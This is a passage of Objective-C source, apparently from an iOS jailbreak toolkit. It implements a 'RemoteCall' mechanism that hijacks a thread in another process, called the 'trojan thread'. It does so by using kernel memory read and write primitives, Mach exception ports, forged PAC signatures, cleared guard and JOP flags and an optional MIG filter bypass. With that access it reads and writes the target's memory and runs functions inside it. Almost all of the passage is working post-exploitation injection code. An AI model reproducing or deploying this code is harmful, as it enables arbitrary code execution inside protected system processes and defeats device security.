    if (!waitexc(exceptionPort, &exc2, newTimeout, false)) {
        printf("(rc) Don't receive second exception on %s thread\n", threadStr);
        return 0;
    }
    uint64_t returnPC = nativestrip(exc2.threadState.__pc);
    uint64_t returnLR = nativestrip(exc2.threadState.__lr);
    printf("(rc) Return exception: name=%s temp=%d exc=0x%x code=[0x%llx 0x%llx] pc=0x%llx lr=0x%llx returnPC=0x%llx returnLR=0x%llx expected=0x%llx x0=0x%llx flags=0x%x\n",
           name, isTempCall,
           exc2.exception,
           exc2.codeFirst,
           exc2.codeSecond,
           exc2.threadState.__pc,
           exc2.threadState.__lr,
           returnPC,
           returnLR,
           nativestrip(lrMarker),
           exc2.threadState.__x[0],
           exc2.threadState.__flags);
    fflush(stdout);
    if (returnPC == pcAddr) {
        printf("(rc) Remote call faulted at function entry: name=%s pc=0x%llx code=[0x%llx 0x%llx]; parking thread before restore\n",
               name, exc2.threadState.__pc, exc2.codeFirst, exc2.codeSecond);
        fflush(stdout);
        if (rc_is_ios16() && isTempCall) {
            [self signState:_trojanThreadAddr withState:&exc2.threadState pc:lrMarker lr:lrMarker];
            RC_IOS16_DEBUG_LOG("(rc.iOS16) signed fault-entry park trap: name=%s pc=0x%llx lr=0x%llx marker=0x%llx\n",
                   name,
                   exc2.threadState.__pc,
                   exc2.threadState.__lr,
                   lrMarker);
            fflush(stdout);
        } else {
            exc2.threadState.__pc = lrMarker;
            exc2.threadState.__lr = lrMarker;
        }
        if (!statereply(&exc2, &exc2.threadState)) {
            printf("(rc) Failed to park faulted remote call thread\n");
            fflush(stdout);
        }
        self.lastError = [NSString stringWithFormat:@"Remote call faulted at %s entry pc=0x%llx", name, exc2.threadState.__pc];
        return 0;
    }
    BOOL unexpectedReturnTrap = (returnPC != nativestrip(lrMarker) && returnLR != nativestrip(lrMarker));
    if (rc_is_ios16() && isTempCall && name && strcmp(name, "ret_gadget") == 0 &&
        returnPC != pcAddr + sizeof(uint32_t) &&
        returnPC != nativestrip(lrMarker)) {
        RC_IOS16_DEBUG_LOG("(rc.iOS16) ret_gadget probe rejected: returnPC=0x%llx expected_pc_after_ret=0x%llx expected_marker=0x%llx returnLR=0x%llx marker=0x%llx code=[0x%llx 0x%llx]\n",
               returnPC,
               pcAddr + sizeof(uint32_t),
               nativestrip(lrMarker),
               returnLR,
               nativestrip(lrMarker),
               exc2.codeFirst,
               exc2.codeSecond);
        fflush(stdout);
        unexpectedReturnTrap = YES;
    }
    if (unexpectedReturnTrap) {
        printf("(rc) Process might have crashed! Unexpected trap: pc=0x%llx lr=0x%llx expected=0x%llx\n",
               exc2.threadState.__pc, exc2.threadState.__lr, lrMarker);
        if (rc_is_ios16()) {
            rc_ios16_log_local_address_probe("unexpected-trap-pc", returnPC);
            rc_ios16_log_local_address_probe("unexpected-trap-lr", returnLR);
            rc_ios16_log_local_address_probe("unexpected-trap-codeSecond", exc2.codeSecond);
        }
        rc_ios16_log_return_path_thread(_trojanThreadAddr, "unexpected-return-trap");
        NSLog(@"%@", NSThread.callStackSymbols);
        self.lastError = [NSString stringWithFormat:@"Process might have crashed! Unexpected trap pc=0x%llx lr=0x%llx", exc2.threadState.__pc, exc2.threadState.__lr];
        if (rc_is_ios16() && isTempCall && _originalThreadNeedsRestore) {
            arm_thread_state64_internal restoreState = _originalState;
            restoreState.__flags = exc2.threadState.__flags;
            RC_IOS16_DEBUG_LOG("(rc.iOS16) restoring original thread from unexpected temp trap: name=%s original_pc=0x%llx original_lr=0x%llx trap_pc=0x%llx trap_lr=0x%llx trap_x0=0x%llx flags=0x%x\n",
                   name,
                   restoreState.__pc,
                   restoreState.__lr,
                   exc2.threadState.__pc,
                   exc2.threadState.__lr,
                   exc2.threadState.__x[0],
                   restoreState.__flags);
            fflush(stdout);
            [self signState:_trojanThreadAddr withState:&restoreState pc:restoreState.__pc lr:restoreState.__lr];
            BOOL restored = statereply(&exc2, &restoreState);
            RC_IOS16_DEBUG_LOG("(rc.iOS16) unexpected temp trap restore reply=%d\n", restored);
            fflush(stdout);
            _originalThreadNeedsRestore = false;
            [self destroyRemoteCall];
            return 0;
        }
        [self destroyRemoteCall];
    }
    uint64_t retValue = exc2.threadState.__x[0];
    if (!statereply(&exc2, &exc2.threadState)) {
        return 0;
    }
    printf("(rc) %s func's retValue = 0x%llx(%llu)\n", name, retValue, retValue);
    if(isTempCall && strcmp(name, "getpid") == 0 && retValue == 0) {
        printf("(rc) getpid failed without spin\n");
        fflush(stdout);
    }
    return retValue;
}

// performSelectorOnMainThread doesn't return result, so we run the entire code block in main thread
- (BOOL)doRemoteCallSyncOnMainThread:(BOOL (^)(void))block {
    if (_termSession) {
        // Terminus session already runs remote calls on the selected target
        // thread (preferring the active/main thread); no port swap needed.
        return block();
    }
    if (!_creatingExtraThread) {
        return block();
    }
    
    // Set exception port on main thread
    uint64_t oldTrojanThreadAddr = _trojanThreadAddr;
    _trojanThreadAddr = ds_kread64(_taskAddr + off_task_threads_next);
    [self setExceptionPortOnThread:_secondExceptionPort forThread:_trojanThreadAddr useMigFilterBypass:NO];
    
    // Make main thread call FAKE_LR_TROJAN. Yes, dispatch_get_main_queue returns the same pointer across processes.
    uint64_t signedFakePC = remotepac(_trojanThreadAddr, FAKE_PC_TROJAN, 0);
    RemoteArbCallWithTimeout(-1, self, dispatch_async_and_wait_f, (uint64_t)dispatch_get_main_queue(), 0, signedFakePC);
    
    // Now the main thread takes over RemoteCall exception handler, do stuff
    excmsg exc;
    if (!waitexc(_secondExceptionPort, &exc, 5000, false)) {
        printf("(rc) Failed to receive exception on main thread\n");
        return false;
    }
    memcpy(&_originalState, &exc.threadState, sizeof(arm_thread_state64_internal));
    statereply(&exc, &exc.threadState);
    BOOL result = block();
    
    // Restore it
    waitexc(_secondExceptionPort, &exc, 1, false);
    _originalState.__flags = exc.threadState.__flags;
    [self signState:_trojanThreadAddr withState:&_originalState pc:nativestrip((uint64_t)getpid) lr:_originalState.__lr];
    if (!statereply(&exc, &_originalState)) {
        return false;
    }
    
    // Now we're back to call thread, remove exception handler
    [self setExceptionPortOnThread:0 forThread:_trojanThreadAddr useMigFilterBypass:NO];
    _trojanThreadAddr = oldTrojanThreadAddr;
    return result;
}

// bool restore_trojan_thread(arm_thread_state64_internal *state)
- (BOOL)restoreTrojanThreadWithState:(arm_thread_state64_internal *)state
{
    excmsg exc;
    if (!waitexc(_firstExceptionPort, &exc, 5000, false)) {
        printf("(rc) Failed to receive exception while restoring\n");
        return false;
    }
    
    state->__flags = exc.threadState.__flags;
    [self signState:_trojanThreadAddr withState:state pc:state->__pc lr:state->__lr];
    if (!statereply(&exc, state)) {
        return false;
    }
    _originalThreadNeedsRestore = false;
    return true;
}

// int destroy_remote_call(void) {
- (int)destroyRemoteCall {
    if (_termSession) {
        rc_term_session_t *s = (rc_term_session_t *)_termSession;
        printf("(rc.term) destroy enter active=%d synthetic=%d thread=0x%llx orig=0x%llx havePending=%d jopSaved=%d\n",
               s->active, s->synthetic, (unsigned long long)s->thread,
               (unsigned long long)s->origThread, s->havePending, s->jopSaved);
        fflush(stdout);
        int synthGone = 0;
        if (s->active && s->synthetic) {
            // Terminate the synthetic worker cleanly via pthread_exit(0) on its
            // pending exception. It has JOP disabled, so the raw PC is accepted.
            if (!s->havePending) {
                if (!waitexc(s->exPort, &s->pending, 1500, false)) {
                    printf("(rc.term) synthetic destroy: no pending exception\n");
                } else {
                    s->havePending = 1;
                }
            }
            if (s->havePending) {
                excmsg pend = s->pending;
                s->havePending = 0;
                arm_thread_state64_internal st = pend.threadState;
                uint64_t exitFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "pthread_exit");
                st.__x[0] = 0;
                st.__pc = nativestrip(exitFn ? exitFn : 0x401ULL);
                st.__lr = RC_TERM_FAKE_LR;
                st.__flags = 0;
                if (rc_term_clear_in_mach_exception(s->thread)) {
                    statereply(&pend, &st);
                    printf("(rc.term) synthetic exit dispatched pc=0x%llx\n",
                           (unsigned long long)st.__pc);
                } else {
                    printf("(rc.term) synthetic destroy: cannot clear TH_IN_MACH_EXCEPTION\n");
                }
            }
            s->active = 0;
            for (int i = 0; i < 100; i++) {
                if (!rc_term_task_has_thread(s->task, s->thread)) { synthGone = 1; break; }
                usleep(10000);
            }
            printf("(rc.term) synthetic exit confirmed=%d\n", synthGone);
            if (!synthGone && rc_is_kernel_ptr(s->thread)) {
                if (s->jopSaved && rc_term_task_has_thread(s->task, s->thread)) {
                    (void)ds_kwrite64_exact(s->thread + RC_TERM_THREAD_MACHINE_FLAGS, s->jopOriginal);
                    s->jopSaved = 0;
                }
                if (rc_term_task_has_thread(s->task, s->thread)) clearguardexc(s->thread);
                // Remove our exception action before the port dies.
                if ([self setExceptionPortOnThread:0 forThread:s->thread useMigFilterBypass:NO]) {
                    printf("(rc.term) synthetic actions cleared after exit timeout\n");
                }
            }
            if (synthGone) {
                s->jopSaved = 0;
                // Do not touch a freed/reused thread slot in
                // restoreInjectedThreadState; the synthetic thread is gone.
                self.threadList = [NSMutableArray new];
                _trojanThreadAddr = 0;
                _injectedTro = 0;
            }
            int targetAlive = rc_term_task_still_alive(s->task, _pid);
            printf("(rc.term) target alive=%d pid=%d task=0x%llx\n",
                   targetAlive, _pid, (unsigned long long)s->task);
            fflush(stdout);
            // Restore original thread JOP flags / clear its exception action.
            if (targetAlive && s->origJopSaved && rc_is_kernel_ptr(s->origThread) && rc_term_task_has_thread(s->task, s->origThread)) {
                (void)ds_kwrite64_exact(s->origThread + RC_TERM_THREAD_MACHINE_FLAGS, s->origJopOriginal);
                s->origJopSaved = 0;
            }
            if (targetAlive && !s->origActionsCleared && rc_is_kernel_ptr(s->origThread) && rc_term_task_has_thread(s->task, s->origThread)) {
                if ([self setExceptionPortOnThread:0 forThread:s->origThread useMigFilterBypass:NO]) {
                    s->origActionsCleared = 1;
                }
                printf("(rc.term) original thread actions cleared=%d\n", s->origActionsCleared);
            }
            [self restoreInjectedTargetState];
            if (s->exPort != MACH_PORT_NULL) {
                mach_port_destruct(mach_task_self_, s->exPort, 0, 0);
                s->exPort = MACH_PORT_NULL;
            }
        } else if (s->active) {
            int stopped = rc_term_session_stop(s, 1500);
            if (stopped) {
                // Let the kernel finish the exception-reply -> user-mode
                // transition before touching JOP flags/actions.  Restoring
                // immediately raced that async conversion and could fault the
                // restored target thread (thermalmonitord died after Powercuff
                // destroy, #99).
                usleep(100000);
                if (s->jopSaved && rc_is_kernel_ptr(s->thread)) {
                    (void)ds_kwrite64_exact(s->thread + RC_TERM_THREAD_MACHINE_FLAGS, s->jopOriginal);
                    s->jopSaved = 0;
                }
                if (rc_is_kernel_ptr(s->thread) && rc_same_ptr(thread_get_task(s->thread), s->task)) {
                    clearguardexc(s->thread);
                }
                [self restoreInjectedTargetState];
                if (rc_is_kernel_ptr(s->thread) && rc_term_task_has_thread(s->task, s->thread)) {
                    if ([self setExceptionPortOnThread:0 forThread:s->thread useMigFilterBypass:NO]) {
                        printf("(rc.term) original thread actions cleared\n");
                    }
                }
                if (s->exPort != MACH_PORT_NULL) {
                    mach_port_destruct(mach_task_self_, s->exPort, 0, 0);
                    s->exPort = MACH_PORT_NULL;
                }
                s->active = 0;
            } else {
                printf("(rc.term) destroy: stop failed; leaving exception port/target action intact\n");
                fflush(stdout);
            }
        } else {
            if (s->jopSaved && rc_is_kernel_ptr(s->thread)) {
                (void)ds_kwrite64_exact(s->thread + RC_TERM_THREAD_MACHINE_FLAGS, s->jopOriginal);
                s->jopSaved = 0;
            }
            if (rc_is_kernel_ptr(s->thread) && rc_same_ptr(thread_get_task(s->thread), s->task)) {
                clearguardexc(s->thread);
            }
            if (s->synthetic) {
                if (s->origJopSaved && rc_is_kernel_ptr(s->origThread) && rc_term_task_has_thread(s->task, s->origThread)) {
                    (void)ds_kwrite64_exact(s->origThread + RC_TERM_THREAD_MACHINE_FLAGS, s->origJopOriginal);
                    s->origJopSaved = 0;
                }
                if (!s->origActionsCleared && rc_is_kernel_ptr(s->origThread) && rc_term_task_has_thread(s->task, s->origThread)) {
                    if ([self setExceptionPortOnThread:0 forThread:s->origThread useMigFilterBypass:NO]) {
                        s->origActionsCleared = 1;
                    }
                }
            }
            [self restoreInjectedTargetState];
            if (s->exPort != MACH_PORT_NULL) {
                mach_port_destruct(mach_task_self_, s->exPort, 0, 0);
                s->exPort = MACH_PORT_NULL;
            }
        }
        if (_dummyThread) {
            pthread_cancel(_dummyThread);
            _dummyThread = NULL;
        }
        free(s);
        _termSession = NULL;
        _firstExceptionPort = MACH_PORT_NULL;
        _secondExceptionPort = MACH_PORT_NULL;
        _trojanMem = 0;
        _trojanMemIsStackFallback = false;
        _trojanMemScratchOffset = 0;
        _success = false;
        _creatingExtraThread = false;
        _originalThreadNeedsRestore = false;
        self.threadList = [NSMutableArray new];
        return 0;
    }
    printf("(rc) destroyRemoteCall enter success=%d trojanMem=0x%llx creatingExtraThread=%d originalNeedsRestore=%d firstPort=0x%x secondPort=0x%x\n",
           _success,
           _trojanMem,
           _creatingExtraThread,
           _originalThreadNeedsRestore,
           _firstExceptionPort,
           _secondExceptionPort);
    fflush(stdout);

    BOOL restoredIOS16ActionsBeforeRemoteCleanup = NO;
    if (rc_is_ios16() && _success && _trojanMem && _creatingExtraThread) {
        uint64_t trojanTro = _trojanThreadAddr ? thread_get_t_tro(_trojanThreadAddr) : 0;
        RC_IOS16_DEBUG_LOG("(rc.iOS16) restore exc-actions before extra-thread cleanup skip_tro=0x%llx\n", trojanTro);
        fflush(stdout);
        [self restoreIOS16ExceptionActionsSkippingThreadRo:trojanTro];
        restoredIOS16ActionsBeforeRemoteCleanup = YES;
    }

    if (_success && _trojanMem) {
        if (_trojanMemIsStackFallback) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) skip munmap for stack fallback trojanMem=0x%llx\n", _trojanMem);
            fflush(stdout);
        } else {
            RemoteArbCallWithTimeout(100, self, munmap, _trojanMem, PAGE_SIZE);
        }

        if (_creatingExtraThread) {
            RemoteArbCallWithTimeout(-1, self, pthread_exit, 0);
        }
        else {
            [self restoreTrojanThreadWithState:&_originalState];
        }
    } else if (_originalThreadNeedsRestore) {
        [self restoreTrojanThreadWithState:&_originalState];
    }

    [self restoreInjectedTargetState];

    if (_firstExceptionPort != MACH_PORT_NULL) {
        mach_port_destruct(mach_task_self_, _firstExceptionPort, 0, 0);
        _firstExceptionPort = MACH_PORT_NULL;
    }
    if (_secondExceptionPort != MACH_PORT_NULL) {
        mach_port_destruct(mach_task_self_, _secondExceptionPort, 0, 0);
        _secondExceptionPort = MACH_PORT_NULL;
    }
    if (rc_is_ios16() && !restoredIOS16ActionsBeforeRemoteCleanup) {
        [self restoreIOS16ExceptionActions];
    }
    if (_dummyThread) {
        if (!rc_is_ios16()) {
            pthread_cancel(_dummyThread);
        }
        _dummyThread = NULL;
    }
    
    self.threadList = [NSMutableArray new];
    _trojanMem = 0;
    _trojanMemIsStackFallback = false;
    _trojanMemScratchOffset = 0;
    _success = false;
    _creatingExtraThread = false;
    _originalThreadNeedsRestore = false;
    _liveContainerRuntime = false;
    
    return 0;
}

- (void)dealloc {
    printf("(rc) RemoteCall dealloc\n");
    fflush(stdout);
    [self destroyRemoteCall];
}

// struct vmshmem *get_shmem_from_cache(uint64_t pageAddr)
- (struct vmshmem *)getShmemFromCache:(uint64_t)pageAddr
{
    for (int i = 0; i < SHMEM_CACHE_SIZE; i++) {
        if (_shmemCache[i].used && _shmemCache[i].remoteAddress == pageAddr)
            return &_shmemCache[i];
    }
    return NULL;
}

// struct vmshmem *put_shmem_in_cache(struct vmshmem *shmem)
- (struct vmshmem *)putShmemInCache:(struct vmshmem *)shmem
{
    for (int i = 0; i < SHMEM_CACHE_SIZE; i++) {
        if (!_shmemCache[i].used) {
            _shmemCache[i] = *shmem;
            _shmemCache[i].used = true;
            return &_shmemCache[i];
        }
    }
    printf("(rc) g_RC_shmemCache full\n");
    return NULL;
}

// struct vmshmem *get_shmem_for_page(uint64_t pageAddr)
- (struct vmshmem *)get_shmemForPage:(uint64_t)pageAddr
{
    struct vmshmem *cached = [self getShmemFromCache:pageAddr];
    if (cached) return cached;

    struct vmshmem newShmem = vmmapremotepage(_vmMap, pageAddr);
    if (!newShmem.localAddress) {
        // 27.0: a freshly mmap'd anonymous page has entry+0x28 == 0
        // (VM_OBJECT_NULL) until it faults.  Fault it in the target first:
        // writable -> memset(page,0,PAGE_SIZE); read-only -> memchr(page,0xff,1).
        uint32_t prot = 0;
        if (vmmapentryneedsfault(_vmMap, pageAddr, &prot)) {
            if (prot & 2) {
                uint64_t args[3] = { pageAddr, 0, PAGE_SIZE };
                [self doRemoteCallStableWithTimeout:100
                                       functionName:(char *)"memset"
                                    functionPointer:(void *)memset
                                              args:args
                                          argCount:3];
            } else if (prot & 1) {
                uint64_t args[3] = { pageAddr, 0xff, 1 };
                [self doRemoteCallStableWithTimeout:100
                                       functionName:(char *)"memchr"
                                    functionPointer:(void *)memchr
                                              args:args
                                          argCount:3];
            }
            newShmem = vmmapremotepage(_vmMap, pageAddr);
        }
    }
    if (!newShmem.localAddress)
            return NULL;
    return [self putShmemInCache:&newShmem];
}

// bool remote_read(uint64_t src, void *dst, uint64_t size)
- (BOOL)remoteRead:(uint64_t)src to:(void *)dst size:(uint64_t)size
{
    if (!src || !dst || !size) return false;
    uint64_t dstAddr = (uint64_t)(uintptr_t)dst;
    uint64_t until = src + size;

    while (src < until) {
        uint64_t remaining = until - src;
        uint64_t offs      = src & PAGE_MASK;
        uint64_t roundUp   = (src + PAGE_SIZE) & ~PAGE_MASK;
        uint64_t copyCount = (roundUp - src < remaining) ? (roundUp - src) : remaining;
        uint64_t pageAddr  = src & ~PAGE_MASK;

        struct vmshmem *page = [self get_shmemForPage:pageAddr];
        if (!page) {
            printf("(rc) remote_read failed: unable to find remote page\n");
            return false;
        }
        memcpy((void *)(uintptr_t)dstAddr, (void *)(uintptr_t)(page->localAddress + offs), (size_t)copyCount);
        src     += copyCount;
        dstAddr += copyCount;
    }
    return true;
}

// uint64_t remote_read64(uint64_t src)
- (uint64_t)remoteRead64From:(uint64_t)src
{
    uint64_t val = 0;
    if (![self remoteRead:src to:&val size:sizeof(val)]) return 0;
    return val;
}

// void remote_hexdump(uint64_t remoteAddr, size_t size)
- (void)remoteHexdumpFrom:(uint64_t)remoteAddr size:(size_t)size
{
    uint8_t *buf = (uint8_t *)malloc(size);
    if (!buf) {
        return;
    }

    if (![self remoteRead:remoteAddr to:buf size:size]) {
        printf("(rc) remote_read failed at 0x%llx\n", (unsigned long long)remoteAddr);
        free(buf);
        return;
    }

    char ascii[17];
    ascii[16] = '\0';
    for (size_t i = 0; i < size; ++i) {
        if ((i % 16) == 0)
            printf("[0x%016llx+0x%03zx] ", (unsigned long long)remoteAddr, i);

        printf("%02X ", buf[i]);
        ascii[i % 16] = (buf[i] >= ' ' && buf[i] <= '~') ? buf[i] : '.';

        if ((i + 1) % 8 == 0 || i + 1 == size) {
            printf(" ");
            if ((i + 1) % 16 == 0) {
                printf("|  %s \n", ascii);
            } else if (i + 1 == size) {
                ascii[(i + 1) % 16] = '\0';
                if ((i + 1) % 16 <= 8) printf(" ");
                for (size_t j = (i + 1) % 16; j < 16; ++j)
                    printf("   ");
                printf("|  %s \n", ascii);
            }
        }
    }

    free(buf);
}

// bool remote_write(uint64_t dst, const void *src, uint64_t size)
- (BOOL)remote_write:(uint64_t)dst from:(const void *)src size:(uint64_t)size
{
    if (!src || !dst || !size) return false;
    
    uint64_t srcAddr = (uint64_t)(uintptr_t)src;
    uint64_t until   = dst + size;

    while (dst < until) {
        uint64_t remaining = until - dst;
        uint64_t offs      = dst & PAGE_MASK;
        uint64_t roundUp   = (dst + PAGE_SIZE) & ~PAGE_MASK;
        uint64_t copyCount = (roundUp - dst < remaining) ? (roundUp - dst) : remaining;
        uint64_t pageAddr  = dst & ~PAGE_MASK;

        struct vmshmem *page = [self get_shmemForPage:pageAddr];
        if (!page) {
            printf("(rc) remote_write failed: unable to find remote page\n");
            return false;
        }

        memcpy((void *)(uintptr_t)(page->localAddress + offs), (const void *)(uintptr_t)srcAddr, (size_t)copyCount);
        dst     += copyCount;
        srcAddr += copyCount;
    }
    return true;
}

//bool remote_write64(uint64_t dst, uint64_t val)
- (BOOL)remote_write64:(uint64_t)dst value:(uint64_t)val
{
    return [self remote_write:dst from:&val size:sizeof(val)];
}

//bool remote_writeStr(uint64_t dst, const char *str)
- (BOOL)remote_write:(uint64_t)dst string:(const char *)str
{
    if (!str) return false;

    size_t len = strlen(str) + 1;
    return [self remote_write:dst from:str size:len];
}

//uint64_t retry_first_thread(bool useMigFilterBypass) {
- (uint64_t)retryFirstThreadWithMigFilterBypass:(BOOL)useMigFilterBypass {
    if (useMigFilterBypass)
        mig_bypass_pause();
    
    sleep(1);
    
    if (useMigFilterBypass)
        mig_bypass_resume();
    
    return ds_kread64(_taskAddr + off_task_threads_next);
}

// NOTE: Do not run this function while "attaching xcode" on iOS 18+, it will make device unstable.
//int init_remote_call(const char* process, bool useMigFilterBypass) {
- (int)initRemoteCallForProcess:(const char *)process useMigFilterBypass:(BOOL)useMigFilterBypass {
    NSOperatingSystemVersion rcVersion = [[NSProcessInfo processInfo] operatingSystemVersion];
    BOOL useIOS16RemoteCall = rc_is_ios16();
    printf("(rc) route process=%s os=%ld.%ld.%ld ios16=%d\n",
           process ?: "(null)",
           (long)rcVersion.majorVersion,
           (long)rcVersion.minorVersion,
           (long)rcVersion.patchVersion,
           useIOS16RemoteCall);
    fflush(stdout);

    if (useIOS16RemoteCall) {
        return [self initRemoteCallForProcessIOS16:process useMigFilterBypass:useMigFilterBypass];
    }

    // iOS 27 / 24A435: use the Terminus-style exception-reply session over
    // libkrw F2 (no PAC signing, no thread_ro direct writes).
    if (process && process[0] != '\0') {
        return [self initRemoteCallTerminusForProcess:process useMigFilterBypass:useMigFilterBypass];
    }

    if (!process || process[0] == '\0') {
        return -1;
    }

    if (is_pac_supported() && !pacsignworks()) {
        self.lastError = @"RemoteCall needs an arm64e/PAC-capable launch context.";
        return -1;
    }

    _liveContainerRuntime = islcruntime();
    if (_liveContainerRuntime) {
        bool localPACWorks = pacsignworks();
        if (!localPACWorks) {
            self.lastError = @"LiveContainer can run the exploit, but this launch context cannot generate arm64e PAC for RemoteCall.";
            return -1;
        }
    }

    uint64_t procAddr = proc_find_by_name(process);
    if (!procAddr) {
        printf("(rc) Unable to find process: %s\n", process);
        return -1;
    }
    printf("(rc) process: %s, pid: %u\n",  process, ds_kread32(procAddr + off_proc_p_pid));
    _taskAddr = proc_task(procAddr);
    if (!_taskAddr) {
        return -1;
    }
    
    mach_port_t firstExceptionPort = createexcport();
    mach_port_t secondExceptionPort = createexcport();
    
    printf("(rc) firstExceptionPort: 0x%x, secondExceptionPort: 0x%x\n", firstExceptionPort, secondExceptionPort);
    
    if (!firstExceptionPort || !secondExceptionPort)
    {
        printf("(rc) Couldn't create exception ports\n");
        mach_port_destruct(mach_task_self_, firstExceptionPort, 0, 0);
        mach_port_destruct(mach_task_self_, secondExceptionPort, 0, 0);
        return -1;
    }
    
    // Make sure the task won't crash after we handle an exception
    if (!rc_excguard_acquire(_taskAddr, _pid, &_targetExcGuardOriginal)) {
        [self restoreInjectedTargetState];
        mach_port_destruct(mach_task_self_, firstExceptionPort, 0, 0);
        mach_port_destruct(mach_task_self_, secondExceptionPort, 0, 0);
        return -1;
    }
    _targetExcGuardSaved = true;
    
    mach_exception_code_t guardCode = 0;
    EXC_GUARD_ENCODE_TYPE(guardCode, GUARD_TYPE_MACH_PORT);
    EXC_GUARD_ENCODE_FLAVOR(guardCode, kGUARD_EXC_INVALID_RIGHT);
    EXC_GUARD_ENCODE_TARGET(guardCode, 0xf503ULL);  // ??? what is 0xf503 value meaning?
    
    uint64_t selfTask = task_self();
    uint64_t firstPortAddr = rc_task_get_ipc_port_object(selfTask, firstExceptionPort);
    uint64_t secondPortAddr = rc_task_get_ipc_port_object(selfTask, secondExceptionPort);
    if (!firstPortAddr || !secondPortAddr) {
        mach_port_destruct(mach_task_self_, firstExceptionPort, 0, 0);
        mach_port_destruct(mach_task_self_, secondExceptionPort, 0, 0);
        [self restoreInjectedTargetState];
        return -1;
    }
    
    pthread_t dummyThread = NULL;
    void *dummyFunc = dlsym(RTLD_DEFAULT, "getpid");
    if (!dummyFunc) {
        mach_port_destruct(mach_task_self_, firstExceptionPort, 0, 0);
        mach_port_destruct(mach_task_self_, secondExceptionPort, 0, 0);
        [self restoreInjectedTargetState];
        return -1;
    }
    int dummyErr = pthread_create_suspended_np(&dummyThread, NULL, (void *(*)(void *))dummyFunc, NULL);
    if (dummyErr != 0 || !dummyThread) {
        mach_port_destruct(mach_task_self_, firstExceptionPort, 0, 0);
        mach_port_destruct(mach_task_self_, secondExceptionPort, 0, 0);
        [self restoreInjectedTargetState];
        return -1;
    }
    mach_port_t dummyThreadMach = pthread_mach_thread_np(dummyThread);
    if (dummyThreadMach == MACH_PORT_NULL) {
        pthread_cancel(dummyThread);
        mach_port_destruct(mach_task_self_, firstExceptionPort, 0, 0);
        mach_port_destruct(mach_task_self_, secondExceptionPort, 0, 0);
        [self restoreInjectedTargetState];
        return -1;
    }
    uint64_t dummyThreadAddr = rc_task_get_ipc_port_kobject(selfTask, dummyThreadMach);
    uint64_t dummyThreadTro = ds_kread64(dummyThreadAddr + off_thread_t_tro);
    mach_port_t threadSelf = mach_thread_self();
    uint64_t selfThreadAddr = rc_task_get_ipc_port_kobject(selfTask, threadSelf);
    uint32_t selfThreadCtid = ds_kread32(selfThreadAddr + off_thread_ctid);
    if (!dummyThreadAddr || !dummyThreadTro || !selfThreadAddr) {
        pthread_cancel(dummyThread);
        mach_port_deallocate(mach_task_self_, threadSelf);
        mach_port_destruct(mach_task_self_, firstExceptionPort, 0, 0);
        mach_port_destruct(mach_task_self_, secondExceptionPort, 0, 0);
        [self restoreInjectedTargetState];
        return -1;
    }
    mach_port_deallocate(mach_task_self_, threadSelf);
    
    _creatingExtraThread = false;
    _firstExceptionPort = firstExceptionPort;
    _secondExceptionPort = secondExceptionPort;
    _firstExceptionPortAddr = firstPortAddr;
    _secondExceptionPortAddr = secondPortAddr;
    _dummyThread = dummyThread;
    _dummyThreadMach = dummyThreadMach;
    _dummyThreadAddr = dummyThreadAddr;
    _dummyThreadTro = dummyThreadTro;
    _selfThreadAddr = selfThreadAddr;
    _selfThreadCtid = selfThreadCtid;
    
    self.threadList = [NSMutableArray new];
    
    int validThreadCount = 0;
    int successThreadCount = 0;
    uint64_t firstThread = 0;
    if (!ds_kread64_checked(_taskAddr + off_task_threads_next, &firstThread) || !rc_is_kernel_ptr(firstThread)) {
        printf("(rc) failed to read target task threads list; aborting\n");
        fflush(stdout);
        [self destroyRemoteCall];
        return -1;
    }

    _trojanThreadAddr = 0;

    if (useMigFilterBypass)
        mig_bypass_resume();

    uint64_t activeCandidates[8];
    int activeCandidateCount = 0;
    uint64_t candidates[16];
    int candidateCount = 0;
    uint64_t anyCandidates[8];
    int anyCandidateCount = 0;
    uint64_t scan = firstThread;
    for (int i = 0; i < 64 && rc_is_kernel_ptr(scan); i++) {
        if (rc_thread_is_blacklisted(scan)) {
            uint64_t nextSkip = 0;
            if (!ds_kread64_checked(scan + off_thread_task_threads_next, &nextSkip)) break;
            if (!rc_is_kernel_ptr(nextSkip) || rc_same_ptr(nextSkip, scan) || rc_same_ptr(nextSkip, _taskAddr + off_task_threads_next)) break;
            scan = nextSkip;
            continue;
        }
        uint64_t tro = thread_get_t_tro(scan);
        if (rc_is_kernel_ptr(tro)) {
            uint64_t task = 0;
            if (ds_kread64_checked(tro + off_thread_ro_tro_task, &task) && rc_same_ptr(task, _taskAddr)) {
                uint64_t kstack = 0;
                bool kstackOk = thread_get_kstackptr_checked(scan, &kstack);
                if (kstackOk && kstack == 0) {
                    for (int r = 0; r < 4; r++) {
                        usleep(1000);
                        kstackOk = thread_get_kstackptr_checked(scan, &kstack);
                        if (!kstackOk || kstack != 0) break;
                    }
                }
                uint64_t cpu = 0, active = 0;
                if (ds_kread64_checked(scan + rc_thread_cpu_offset(), &cpu) && rc_is_kernel_ptr(cpu)) {
                    ds_kread64_checked(cpu + 0x30ULL, &active);
                }
                bool kstackValid = kstackOk && rc_is_kernel_ptr(kstack);
                printf("(rc) thread[%d]=0x%llx kstack=0x%llx%s active=0x%llx\n",
                       i, (unsigned long long)scan, (unsigned long long)kstack,
                       kstackValid ? "" : "(inactive)", (unsigned long long)active);
                fflush(stdout);
                validThreadCount++;
                if (rc_same_ptr(active, scan)) {
                    if (activeCandidateCount < 8) activeCandidates[activeCandidateCount++] = scan;
                } else if (kstackValid) {
                    if (candidateCount < 8) candidates[candidateCount++] = scan;
                } else if (anyCandidateCount < 8) {
                    anyCandidates[anyCandidateCount++] = scan;
                }
            }
        }
        uint64_t next = 0;
        if (!ds_kread64_checked(scan + off_thread_task_threads_next, &next)) break;
        if (!rc_is_kernel_ptr(next) || rc_same_ptr(next, scan) || rc_same_ptr(next, _taskAddr + off_task_threads_next)) break;
        scan = next;
    }
    uint64_t orderedCandidates[16];
    int orderedCount = 0;
    for (int i = 0; i < activeCandidateCount && orderedCount < 16; i++) orderedCandidates[orderedCount++] = activeCandidates[i];
    for (int i = 0; i < candidateCount && orderedCount < 16; i++) orderedCandidates[orderedCount++] = candidates[i];
    for (int i = 0; i < anyCandidateCount && orderedCount < 16; i++) orderedCandidates[orderedCount++] = anyCandidates[i];
    for (int i = 0; i < orderedCount; i++) candidates[i] = orderedCandidates[i];
    candidateCount = orderedCount;
    printf("(rc) Valid threads: %d, injection candidates: %d\n", validThreadCount, candidateCount);
    fflush(stdout);
    if (candidateCount == 0) {
